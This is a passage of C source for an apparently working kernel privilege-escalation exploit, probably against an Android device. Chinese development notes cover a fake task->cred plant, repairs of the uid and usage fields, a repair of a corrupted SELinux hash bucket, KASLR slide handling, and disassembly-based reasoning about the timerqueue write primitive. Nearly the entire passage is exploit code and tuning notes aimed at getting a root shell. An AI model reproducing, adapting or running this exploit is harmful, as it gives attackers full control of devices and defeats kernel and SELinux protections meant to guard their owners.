            memset(&fc, 0, sizeof(fc));
            if (stage_write(g_child_task + OFF_TASK_CRED, 2,
                            what, raw, &fc))
                park_forever("fake cred plant failed");
            logf("[+] fake cred A=%#llx planted at task->cred\n", fc.A);
            /*
             * rb_node 覆盖的字段修复（成功版 rol_timer.c.bak2 的铁律）:
             *   [A+0x00, A+0x08) usage+uid <- parent 指针 (脏)
             *   [A+0x08, A+0x10) gid+suid  <- rb_right (脏/0)
             *   [A+0x10, A+0x18) sgid+euid <- target 指针 (脏)
             * 两个修复零写必须保留: 否则 child exec 后 uid=garbage。
             */
            /* ★ 2026-11-28 (19.16): 先修 usage=1, 再修 uid。
             * 8 字节写 A+0x00 = 1 -> usage=1 + uid=0 一次到位。
             * 只修 uid 不修 usage 的后果 (作者 4.10 今早实测):
             *   usage 被 parent 指针填成 0xffffff81xxxxxxxx (巨大值),
             *   内核 MKP 的 check_cred 判定 cred 非法 ->
             *   "mkp action warning exceeds threshold for policy:4" ->
             *   PANIC check_cred+0x11c/0x12c (log.db 实证 id=32089)。
             * mode=3 可写任意 4 字节对齐值, 所以能精确写 1 而不是只能写 0。
             */
            g_write_val = 4ULL;   /* rb_erase masks & ~3, so 1 -> 0; use 4 */
            if (stage_write(fc.A + 0x00, 3, "fake_usage", raw, NULL))
                park_forever("fake usage fix failed");
            if (stage_write(fc.A + 0x10, 0, "fake_sgid_euid", raw, NULL))
                park_forever("fake sgid/euid fix failed");
            logf("[+] fake cred repaired (usage=1 uid/gid/sgid/euid = 0)\n");
            /*
             * ★ 2026-11-27 夜: 删除第二刀 (real_cred mode=3)。
             * 证据: 18.4 两次实测 real_cred=init_cred 即死; 而 18.5 的
             * dmesg 复盘显示 "child 卡 W4" 是旧 pipe 通道问题的误判,
             * fork/exec 交接读的是 task->cred (exec_creds 重新装
             * prepare_creds 的对象), real_cred 不参与交接, 单刀足够。
             */
        }
        /*
         * ★ 2026-11-27 夜: 删除 tqhead×3 清空。
         * 依据: SamTimer PR2 的前提是"parked 进程持有 stale
         * timerqueue_node"。本链路 timer 节点都在 trigger 进程
         * (run_target/run_plant 的 T) 里, child 从未武装 CPU timer,
         * 三个头本来就是空树, 写了也是 0->0 空转, 纯浪费 3 次竞态。
         */
    }
    /* ★ 2026-11-28 (19.16): 原先这里的 "-7 + 桶255修复" 整段删除。
     * selinux 已在 cred 写之前用 +0 零写清掉, 且完全不碰 sel_netport_hash,
     * 所以既没有桶255 破坏, 也没有 mode=3 双写竞态 (19.6 的阻塞直接消失)。
     */
    /*
     * bucket-255 repair-only mode, 第 3 版（2026-11-29 10:50, 29 节）。
     *
     * Usage: rol_timer_repair3 repair      （拿 root 之后、联网之前跑）
     *
     * 前两版（25.2 的六连败）为什么必败 —— 本机内核 timerqueue_del 反汇编
     * （boot/kernel_raw + pstore 现场 0x2eb0 那段）:
     *
     *   233090: str x9, [x10]          写 1: *(rb_left = target) = parent(写入值)
     *   2331a0: ldr x9, [x8, #0x10]   读 *(写入值+0x10)，跟 node 比
     *   2331f0: str x10, [x8, #8]     写 2: *(写入值+8) = target   (几乎必走)
     *
     * mode=3 每次“写两下”，不是一下。写 2 躲不开:
     *   第 6 次 V=prev(STATE-8)   -> 写 2 落 STATE+0，enforcing 那排被冲烂
     *   第 7 次 V=&list(STATE-0x10)-> 写 2 落回 prev 自己，刚修好的值被冲成自指
     * 28.9 的“连带落点在 status_page”只算了 ldr 那条，漏了 str 这条。
     *
     * 所以 prev 硬修不了: 最终值要么等于 V 本身(=正确值时又必然被写 2 冲掉)，
     * 要么落别处。换个思路 —— 不修 prev，让桶头 next/prev 都指向 X，
     * 再让 X 指回桶头，凑一个合法的双节点环:
     *
     *   桶步长 24 = { lock 8 字节, list_head 16 字节 }
     *   bkt[i].list.next = STATE - 0x1800 + i*24 + 8
     *   bkt[i].list.prev = 上面 + 8
     *   head = bkt[255].next  (STATE-0x10)   x = bkt[254].next (STATE-0x28)
     *
     *   步 A: target = x,     V = head -> bkt254.next = head ; bkt255.prev = x
     *   步 B: target = head, V = x     -> bkt255.next = x   ; bkt254.prev = head
     *
     * 终态: 255: next=x prev=x ; 254: next=head prev=head ; x.next=head x.prev=head
     *   list_add(桶255): next->prev(x.prev=head)==prev(head) ✓ prev->next==next ✓
     *   遍历: head -> x -> head 终止 ✓   (x 的 psec 落在 254 的 lock 高半 = 0, 不匹配)
     *   顺序必须 A 先 B 后: 只做 B 的话 next 还指自己, prev 已经是 x, 一 bind 就崩;
     *   只做 A 的话桶 255 的状态跟修之前一样(不更糟), 桶 254 照常安全.
     *   不依赖 255/254 当时是不是空桶(老条目变成不可达孤儿, rcu 不释放, 无害).
     *   代价: 254 跟 255 共用一条链, 多走几步; 桶 254 的端口(0xfe 结尾)被牺牲当 X.
     *
     * 已知残留: 如果 erase 时这个 stale node 正好是那个 hrtimer base 的 head->next,
     * timerqueue_del 会把 head->next 写成 V (232f1c). V=x 时 expires 读到的是个大值,
     * 下一次 add 就自愈; V=head (步 A) 时 expires = *(STATE+8) 是个小值, 该 base 之后
     * 新加的 timer 都不再触发 reprogram, 表现为定时器偶尔晚触发, 不致命.
     */
    if (g_repair)
    {
        unsigned long long st = SELINUX_STATE_STATIC + g_slide;
        unsigned long long h = st - 0x1800ULL;
        unsigned long long b254 = h + 254ULL * 24ULL;
        unsigned long long b255 = h + 255ULL * 24ULL;
        unsigned long long head = b255 + 8ULL;   /* bkt255.next */
        unsigned long long x = b254 + 8ULL;      /* bkt254.next */

        if (!g_slide)
            park_forever("repair: no KASLR slide");
        if (b255 + 24ULL != st)
            park_forever("repair: hash layout mismatch");
        logf("[repair] state=%#llx b254=%#llx b255=%#llx\n", st, b254, b255);
        logf("[repair] head=%#llx x=%#llx align=%d/%d\n", head, x,
             (int)(head % 4 == 0), (int)(x % 4 == 0));

        g_write_val = head;
        if (stage_write(x, 3, "repairA(bkt254.next=head,bkt255.prev=x)",
                        raw, NULL))
            park_forever("repair A failed (nothing changed, still broken)");
        logf("[repair] A landed\n");

        int repaired = 0;

        for (int round = 1; round <= 5; round++)
        {
            g_write_val = x;
            if (!stage_write(head, 3, "repairB(bkt255.next=x,bkt254.prev=head)",
                             raw, NULL))
            {
                repaired = 1;
                break;
            }
            logf("[repair] B round %d exhausted\n", round);
        }
        if (repaired)
            logf("[repair] BUCKET255_REPAIRED (verify: bind a port ending in 0xff)\n");
        else
            logf("[repair] B NEVER LANDED -- bucket255 still broken, "
                 "reboot to get a clean state\n");
        park_forever("repair done");
    }
    logf("[+] cred writes landed, waking child\n");
    diagw("P_go_write_before go_fd=%d childpid=%d task=%#llx\n",
          go_fd, (int)C, g_child_task);

    /* 文件信箱替代 pipe：写一个 flag 文件即可唤醒 child */
    {
        int gf = open("/data/local/tmp/work2/go.flag",
                      O_WRONLY | O_CREAT | O_TRUNC, 0666);
        ssize_t gw = -1;

        if (gf >= 0)
        {
            gw = write(gf, "A", 1);
            close(gf);
        }
        diagw("P_go_write_after flag_ret=%d errno=%d\n", (int)gw, errno);
        if (gw != 1)
            logf("[!] child wake flag write failed\n");
    }
    close(go_fd);

    {
        struct child_report rep;
        struct pollfd pf = {.fd = st_fd, .events = POLLIN};
        ssize_t rn = -1;

        if (poll(&pf, 1, 90000) > 0)
            rn = read(st_fd, &rep, sizeof(rep));
        close(st_fd);
        if (rn == (ssize_t)sizeof(rep) && rep.magic == CHILD_MAGIC)
        {
            logf("[+] child report uid=%d euid=%d setuid(0)=%d errno=%d resuid=%d/%d/%d\n",
                 rep.uid, rep.euid, rep.setuid_ret, rep.setuid_errno,
                 rep.ruid, rep.reuid, rep.rsuid);
            if (rep.setuid_ret != 0 || rep.reuid != 0)
                logf("[!] child did not reach euid 0\n");
        }
        else
        {
            logf("[!] child report missing (n=%zd)\n", rn);
        }
    }

    {
        int st = 0;

        if (waitpid(C, &st, 0) == C)
            logf("[+] child exit status=%#x\n", st);
    }
    if (g_fake_stage)
        park_forever("fake cred page held; reboot to clean");
    if (g_held)
        park_forever("root shell finished; failed-plant zombies are held");
    logf("[+] done\n");
    return 0;
}
